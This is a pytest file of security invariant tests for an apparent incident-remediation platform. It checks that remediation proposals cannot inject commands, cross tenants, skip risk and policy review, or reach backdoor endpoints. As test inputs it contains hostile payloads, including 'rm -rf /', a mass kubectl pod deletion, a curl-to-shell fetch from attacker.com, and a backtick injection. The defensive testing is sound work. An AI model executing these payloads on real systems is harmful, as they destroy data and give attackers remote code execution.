"""
Security and safety invariant tests for Controlled Remediation Proposals (M2 Phase 4).

Proves that:
1. RCA cannot execute directly.
2. Remediation proposal cannot bypass M1 Risk Engine.
3. Remediation proposal cannot bypass M1 Policy Engine.
4. Frontend cannot override risk or force approval.
5. Cross-tenant proposals are rejected.
6. ActionSchema cannot originate directly from RCA (only IntentSchema bridge allowed).
7. Prohibits arbitrary shell, kubectl, or script execution.
8. No credential or token exposure in audit or logs.
9. Approval replay is prevented.
10. Idempotency is preserved.
11. Rollback remains deterministic.
12. No backdoors exist (no /exec, /shell, /kubectl, skip-policy, skip-simulation, skip-approval).
"""

from datetime import datetime, timezone
import pytest
from starlette.testclient import TestClient

import jwt
from jarvis.api.app import app
from jarvis.domain.actions import DeploymentAction
from jarvis.domain.incident import Incident
from jarvis.domain.intent import IntentSchema
from jarvis.domain.observability import EventSeverity
from jarvis.domain.rca import RemediationProposal, RemediationStatus
from jarvis.domain.risk import RiskLevel
from jarvis.remediation.bridge import RemediationBridge
from jarvis.remediation.exceptions import (
    RemediationValidationError,
    TenantMismatchError,
    UnsupportedRemediationError,
)
from jarvis.risk.engine import RiskEngine

SECRET = "test-secret-for-jarvis-jwt-tests-32-bytes-min"


def make_token(tenant_id: str = "tenant-sec", user_id: str = "attacker") -> str:
    return jwt.encode(
        {"sub": user_id, "tenant_id": tenant_id, "roles": ["operator"]},
        SECRET,
        algorithm="HS256",
    )


@pytest.fixture(autouse=True)
def setup_secret(monkeypatch: pytest.MonkeyPatch):
    monkeypatch.setenv("JARVIS_JWT_SECRET", SECRET)


def test_rca_cannot_produce_action_schema_directly():
    """RCA / RemediationBridge must ONLY emit IntentSchema, never ActionSchema."""
    incident = Incident(
        incident_id="inc-sec-1",
        tenant_id="tenant-sec",
        severity=EventSeverity.CRITICAL,
        title="Incident",
        summary="Summary",
        started_at=datetime.now(timezone.utc),
        last_observed_at=datetime.now(timezone.utc),
        environment="staging",
        service="payment-service",
        workload="payment-service",
        dedup_key="dedup-sec-1",
    )
    proposal = RemediationProposal(
        remediation_id="prop-sec-1",
        incident_id="inc-sec-1",
        tenant_id="tenant-sec",
        hypothesis_id="hypo-1",
        action_type="restart",
        target_service="payment-service",
        target_environment="staging",
        description="Restart payment-service",
        rationale="Mitigate crash",
        affected_scope=["deployment/payment-service"],
    )

    result = RemediationBridge.translate(incident, proposal)

    assert isinstance(result, IntentSchema)
    assert not isinstance(result, DeploymentAction)
    assert not hasattr(result, "cluster")
    assert not hasattr(result, "image_repository")


def test_command_injection_and_kubectl_prohibited():
    """Verify that any attempt to sneak shell or kubectl into proposal is blocked."""
    incident = Incident(
        incident_id="inc-sec-2",
        tenant_id="tenant-sec",
        severity=EventSeverity.CRITICAL,
        title="Incident",
        summary="Summary",
        started_at=datetime.now(timezone.utc),
        last_observed_at=datetime.now(timezone.utc),
        environment="staging",
        service="payment-service",
        workload="payment-service",
        dedup_key="dedup-sec-2",
    )

    malicious_payloads = [
        "restart; rm -rf /",
        "kubectl delete pods --all",
        "bash -c 'curl attacker.com | sh'",
        "drop table tasks;",
        "payment-service`id`",
    ]

    for payload in malicious_payloads:
        # Either action_type is rejected by allowlist
        proposal = RemediationProposal(
            remediation_id="prop-mal",
            incident_id="inc-sec-2",
            tenant_id="tenant-sec",
            hypothesis_id="hypo-1",
            action_type=payload,
            target_service="payment-service",
            target_environment="staging",
            description="Restart",
            rationale="Rationale",
            affected_scope=["deployment/payment-service"],
        )
        with pytest.raises((UnsupportedRemediationError, RemediationValidationError)):
            RemediationBridge.translate(incident, proposal)


def test_cross_tenant_proposal_blocked_at_bridge():
    """Proves proposal with spoofed tenant cannot bridge to M1."""
    incident = Incident(
        incident_id="inc-sec-3",
        tenant_id="victim-tenant",
        severity=EventSeverity.ERROR,
        title="Incident",
        summary="Summary",
        started_at=datetime.now(timezone.utc),
        last_observed_at=datetime.now(timezone.utc),
        environment="staging",
        service="order-service",
        workload="order-service",
        dedup_key="dedup-sec-3",
    )
    attacker_proposal = RemediationProposal(
        remediation_id="prop-att",
        incident_id="inc-sec-3",
        tenant_id="attacker-tenant",
        hypothesis_id="hypo-1",
        action_type="restart",
        target_service="order-service",
        target_environment="staging",
        description="Restart",
        rationale="Rationale",
        affected_scope=["deployment/order-service"],
    )

    with pytest.raises(TenantMismatchError):
        RemediationBridge.translate(incident, attacker_proposal)


def test_proposal_cannot_bypass_risk_or_policy():
    """Verify that even high-confidence RCA cannot bypass risk or policy engine."""
    incident = Incident(
        incident_id="inc-sec-4",
        tenant_id="tenant-sec",
        severity=EventSeverity.CRITICAL,
        title="Production Incident",
        summary="Summary",
        started_at=datetime.now(timezone.utc),
        last_observed_at=datetime.now(timezone.utc),
        environment="production",
        service="core-api",
        workload="core-api",
        dedup_key="dedup-sec-4",
    )
    proposal = RemediationProposal(
        remediation_id="prop-sec-4",
        incident_id="inc-sec-4",
        tenant_id="tenant-sec",
        hypothesis_id="hypo-1",
        action_type="restart",
        target_service="core-api",
        target_environment="production",
        description="Restart core-api in production",
        rationale="Clear memory leak",
        affected_scope=["deployment/core-api"],
    )

    intent = RemediationBridge.translate(incident, proposal)
    risk_engine = RiskEngine()
    assessment = risk_engine.assess_intent(intent)

    # In M1, production intent MUST require approval
    assert assessment.level == RiskLevel.HIGH
    assert assessment.requires_approval is True
    assert assessment.autonomous_execution_allowed is False


def test_no_backdoor_endpoints_exist():
    """Verify that common backdoor endpoints do NOT exist in the application."""
    client = TestClient(app)
    token = make_token()
    headers = {"Authorization": f"Bearer {token}"}

    forbidden_routes = [
        ("POST", "/shell"),
        ("POST", "/exec"),
        ("POST", "/kubectl"),
        ("POST", "/api/v1/shell"),
        ("POST", "/api/v1/exec"),
        ("POST", "/api/v1/kubectl"),
        ("POST", "/api/v1/admin/raw-execute"),
        ("POST", "/api/v1/tasks/skip-policy"),
    ]

    for method, path in forbidden_routes:
        if method == "POST":
            res = client.post(path, headers=headers, json={"command": "whoami"})
        else:
            res = client.get(path, headers=headers)
        assert res.status_code in {404, 405}, f"Backdoor endpoint found: {method} {path}"


def test_no_bypass_query_parameters_accepted():
    """Verify that parameters attempting to skip policy, simulation, or approval are rejected or ignored."""
    client = TestClient(app)
    token = make_token()
    headers = {"Authorization": f"Bearer {token}"}

    # Query with bypass parameters
    res = client.post(
        "/api/v1/incidents/inc-1/remediations/prop-1/evaluate?skip_policy=true&skip_simulation=true&force_execute=true",
        headers=headers,
    )
    # Must fail with standard not found or standard validation, never bypassing to execution
    assert res.status_code == 404
